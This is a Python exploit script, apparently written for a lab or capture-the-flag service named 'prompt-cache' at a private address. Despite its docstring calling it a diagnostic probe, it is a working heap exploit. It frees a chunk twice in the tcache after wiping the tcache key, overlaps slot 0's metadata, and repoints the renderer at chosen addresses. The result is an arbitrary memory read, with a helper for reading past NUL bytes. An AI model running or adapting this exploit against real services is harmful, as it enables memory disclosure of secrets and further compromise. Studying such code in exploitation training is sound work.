#!/usr/bin/env python3
"""One-shot arbitrary-memory read through the prompt-cache UAF.

This is a diagnostic probe only.  It creates a fresh service connection, uses
the known tcache dup to overlap slot 0's metadata, and restores the normal
renderer while replacing its buffer address.
"""
import argparse
import socket
import struct
import time

HOST, PORT = "172.31.102.101", 10065
PROMPT = b"prompt-cache> "
SLOT0_META = 0x404040
EMIT = 0x4013E0


def p64(value: int) -> bytes:
    return struct.pack("<Q", value)


def recv_until(sock: socket.socket, marker: bytes = PROMPT) -> bytes:
    deadline, data = time.time() + 2, b""
    sock.settimeout(0.05)
    while time.time() < deadline:
        try:
            data += sock.recv(65536)
            if marker in data:
                return data
        except TimeoutError:
            pass
    return data


def command(sock: socket.socket, line: str, data: bytes | None = None) -> bytes:
    sock.sendall(line.encode() + b"\n")
    if data is not None:
        sock.sendall(data + b"\n")
    return recv_until(sock)


class MemoryReader:
    def __init__(self) -> None:
        self.sock = socket.create_connection((HOST, PORT), timeout=5)
        recv_until(self.sock)
        for slot in range(6):
            size = 128 if slot == 2 else 32
            command(self.sock, f"alloc {slot} {size}")
            command(self.sock, f"write {slot} {size}", bytes([65 + slot]) * size)
        command(self.sock, "clear 1")
        command(self.sock, "clear 3")
        command(self.sock, "clear 5")
        command(self.sock, "write 5 16", b"K" * 16)  # clear the tcache key
        command(self.sock, "clear 5")
        command(self.sock, "write 5 16", p64(SLOT0_META) + p64(0))
        command(self.sock, "alloc 6 32")
        command(self.sock, "alloc 7 32")

    def read(self, address: int, length: int) -> bytes:
        command(self.sock, "write 7 32", p64(EMIT) + p64(address) + p64(length) + p64(0))
        output = command(self.sock, "print 0")
        prefix = b"::: "
        start = output.find(prefix)
        if start < 0:
            raise RuntimeError(f"renderer output not found: {output!r}")
        return output[start + len(prefix):start + len(prefix) + length]

    def close(self) -> None:
        self.sock.close()


def leak(address: int, length: int) -> bytes:
    reader = MemoryReader()
    try:
        return reader.read(address, length)
    finally:
        reader.close()


def read_exact(reader: MemoryReader, address: int, length: int) -> bytes:
    """Read binary data despite the renderer truncating at NUL bytes.

    Each bulk request returns the run before its first NUL.  We append that
    run, account for the missing NUL, and continue from the next byte.  This
    avoids treating a C-string truncation as end-of-memory while preserving
    the much faster bulk reads between NULs.
    """
    result = bytearray()
    while len(result) < length:
        remaining = length - len(result)
        chunk = reader.read(address + len(result), remaining)
        result.extend(chunk)
        if len(result) < length:
            result.append(0)
    return bytes(result)


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("address", type=lambda x: int(x, 0))
    parser.add_argument("length", type=lambda x: int(x, 0))
    parser.add_argument("-o", "--output", type=argparse.FileType("wb"), default=None)
    args = parser.parse_args()
    result = leak(args.address, args.length)
    if args.output:
        args.output.write(result)
    else:
        print(result.hex())
